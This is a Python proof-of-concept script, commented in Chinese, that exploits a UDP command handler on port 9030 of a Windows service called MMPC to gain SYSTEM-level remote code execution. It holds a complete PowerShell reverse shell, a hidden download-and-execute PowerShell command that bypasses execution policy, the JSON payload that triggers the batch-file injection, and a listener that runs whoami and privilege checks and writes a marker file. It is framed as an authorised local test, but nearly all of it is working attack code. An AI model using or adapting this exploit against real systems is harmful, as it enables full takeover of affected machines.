#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""mmpc9030_rce_demo.py — 9030 `killallproc` → kill3.bat → PowerShell 反向 TCP 回连（授权测试）

背景（REA 已核实，MMPC.exe sha256 2588ef27…）：
  * 9030 分派器把 `{"type":"killallproc","cmd3":...}` 交给 FUN_0043a010；
  * FUN_0043a010 把 cmd3 原样写成 `<安装目录>\\kill3.bat`，随后
    FUN_0043b8b0(path) → CreateProcessW(NULL, L"<安装目录>\\kill3.bat", ...)；
  * 服务以 SYSTEM / Session 0 运行 ⇒ 批处理及其子进程（PowerShell）均为 SYSTEM。
  * 线上 JSON 载荷上限 1023 字节，所以 cmd3 只放一行下载器，真正的脚本走 HTTP。

本脚本在**同一台机器**上模拟“攻击者”和“被控端”，用于 GitHub Actions / 本地闭环：
  1) 起 HTTP 服务（供 PowerShell 下载 rev_shell.ps1）
  2) 起 TCP 监听 127.0.0.1:4444，等待反向连接
  3) 发送 9030 killallproc（cmd3 = powershell 下载并执行 rev_shell.ps1）
  4) 通过反向连接下发 whoami/hostname/写 marker 等命令并读取输出
  5) 断言回连身份为 `nt authority\\system`；快照 kill3.bat 与 marker

Python 3.8+ 标准库，无第三方依赖。仅用于自有/授权环境。
"""

import argparse
import base64
import json
import os
import socket
import subprocess
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

MAX_PAYLOAD = 1023
REV_PORT = 4444
HTTP_PORT = 8080

REV_SHELL = r'''$ErrorActionPreference = 'SilentlyContinue'
$client = New-Object Net.Sockets.TcpClient
$client.Connect('127.0.0.1', %(port)d)
$stream = $client.GetStream()
$writer = New-Object IO.StreamWriter($stream)
$reader = New-Object IO.StreamReader($stream)
$writer.AutoFlush = $true
$writer.WriteLine('HELLO ' + (whoami))
while (($line = $reader.ReadLine()) -ne $null) {
    if ($line -eq 'EXIT') { break }
    $out = ''
    try { $out = (Invoke-Expression $line 2>&1 | Out-String) } catch { $out = $_.Exception.Message }
    $out = $out -replace "`r?`n", ' | '
    $writer.WriteLine('OUT ' + $out)
}
$client.Close()
'''


def build_cmd3(http_port, listen_port):
    """一行批处理命令：下载 rev_shell.ps1 并执行（含防火墙可见的本地回环地址）。"""
    url = "http://127.0.0.1:%d/rev_shell.ps1" % http_port
    return ("powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass "
            "-Command \"IEX((New-Object Net.WebClient).DownloadString('%s'))\"" % url)


def payload_bytes(cmd3):
    obj = {"type": "killallproc", "cmd1": "", "cmd3": cmd3}
    raw = json.dumps(obj, separators=(",", ":"), ensure_ascii=False).encode("utf-8")
    return raw


class Handler(BaseHTTPRequestHandler):
    script = b""

    def do_GET(self):  # noqa: N802
        if self.path.startswith("/rev_shell.ps1"):
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Length", str(len(self.script)))
            self.end_headers()
            self.wfile.write(self.script)
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, fmt, *args):
        pass


class RevSession(object):
    def __init__(self):
        self.sock = None
        self.peer = None
        self.lines = []
        self.lock = threading.Lock()
        self.ready = threading.Event()
        self.done = threading.Event()
        self.thread = None

    def start(self, port, timeout):
        self.thread = threading.Thread(target=self._accept, args=(port, timeout), daemon=True)
        self.thread.start()

    def _accept(self, port, timeout):
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("127.0.0.1", port))
        srv.listen(4)
        srv.settimeout(timeout)
        try:
            self.sock, self.peer = srv.accept()
            self.ready.set()
            self._run_session()
        except socket.timeout:
            pass
        except OSError as exc:
            self.lines.append("ACCEPT-ERROR %s" % exc)
        finally:
            try:
                srv.close()
            except OSError:
                pass
            self.done.set()

    def _readline(self):
        data = b""
        while True:
            ch = self.sock.recv(1)
            if not ch:
                return None
            if ch == b"\n":
                return data.decode("utf-8", "replace").rstrip("\r")
            data += ch

    def _run_session(self):
        first = self._readline()
        if first:
            self.lines.append("GREETING " + first)
        commands = [
            "whoami",
            "hostname",
            "whoami /priv | findstr /i SeDebugPrivilege",
            "echo RCE-MARKER-%d > C:\\oe_rce_marker.txt" % int(time.time()),
            "type C:\\oe_rce_marker.txt",
        ]
        for cmd in commands:
            try:
                self.sock.sendall((cmd + "\n").encode("utf-8"))
                line = self._readline()
                if line is None:
                    break
                self.lines.append("CMD %s" % cmd)
                self.lines.append("RESP " + line)
            except OSError:
                break
        try:
            self.sock.sendall(b"EXIT\n")
        except OSError:
            pass
        try:
            self.sock.close()
        except OSError:
            pass


def wait_udp_listener(timeout=30):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(0.3)
            s.sendto(b'{"type":"desktop-type"}', ("127.0.0.1", 9030))
            try:
                data = s.recv(64)
                if data:
                    s.close()
                    return True, data.decode("utf-8", "replace")
            except socket.timeout:
                pass
            s.close()
        except OSError:
            pass
        time.sleep(1.0)
    return False, ""


def main(argv=None):
    ap = argparse.ArgumentParser()
    ap.add_argument("--mmpc-host", default="127.0.0.1")
    ap.add_argument("--mmpc-port", type=int, default=9030)
    ap.add_argument("--rev-port", type=int, default=REV_PORT)
    ap.add_argument("--http-port", type=int, default=HTTP_PORT)
    ap.add_argument("--oe-dir", default=os.environ.get("OE_DIR", ""),
                    help="MMPC 安装目录（取 kill3.bat）")
    ap.add_argument("--out", default="rce_out")
    ap.add_argument("--wait", type=float, default=90.0)
    args = ap.parse_args(argv)

    os.makedirs(args.out, exist_ok=True)
    script = (REV_SHELL % {"port": args.rev_port}).encode("utf-8")
    with open(os.path.join(args.out, "rev_shell.ps1"), "wb") as f:
        f.write(script)
    Handler.script = script

    httpd = ThreadingHTTPServer(("127.0.0.1", args.http_port), Handler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()

    sess = RevSession()
    sess.start(args.rev_port, args.wait)

    up, banner = wait_udp_listener(20)
    results = {"mmpc_udp_listening": up, "banner": banner}
    if not up:
        results["verdict"] = "FAIL"
        results["error"] = "MMPC 9030 未响应"
    else:
        cmd3 = build_cmd3(args.http_port, args.rev_port)
        payload = payload_bytes(cmd3)
        results["cmd3"] = cmd3
        results["json_payload_bytes"] = len(payload)
        if len(payload) > MAX_PAYLOAD:
            results["verdict"] = "FAIL"
            results["error"] = "JSON 超过 1023 字节"
        else:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.sendto(payload, (args.mmpc_host, args.mmpc_port))
            s.close()
            results["sent_utc"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
            sess.done.wait(args.wait)
            results["connected"] = sess.ready.is_set()
            results["peer"] = sess.peer
            results["lines"] = sess.lines
            greeting = ""
            for line in sess.lines:
                if line.startswith("GREETING "):
                    greeting = line[len("GREETING "):]
                    break
            results["greeting"] = greeting
            results["system"] = "nt authority\\system" in greeting.lower()
            marker_path = "C:\\oe_rce_marker.txt"
            results["marker_exists"] = os.path.exists(marker_path)
            if results["marker_exists"]:
                try:
                    results["marker_text"] = open(marker_path, "r", errors="replace").read()
                except OSError as exc:
                    results["marker_text"] = "ERROR %s" % exc
            if args.oe_dir:
                bat = os.path.join(args.oe_dir, "kill3.bat")
                if os.path.exists(bat):
                    with open(bat, "r", errors="replace") as f:
                        results["kill3_bat"] = f.read()
                    results["kill3_bat_matches"] = results["kill3_bat"].strip() == cmd3
                else:
                    results["kill3_bat"] = "MISSING"
            ok = bool(results.get("connected")) and bool(results.get("system"))
            results["verdict"] = "PASS" if ok else "FAIL"

    with open(os.path.join(args.out, "results.json"), "w", encoding="utf-8") as f:
        json.dump(results, f, ensure_ascii=False, indent=2)
    text = json.dumps(results, ensure_ascii=False, indent=2)
    print(text)
    print("RESULT:", results.get("verdict"))
    return 0 if results.get("verdict") == "PASS" else 1


if __name__ == "__main__":
    if sys.version_info < (3, 6):
        raise SystemExit("Python 3.6+ required")
    sys.exit(main())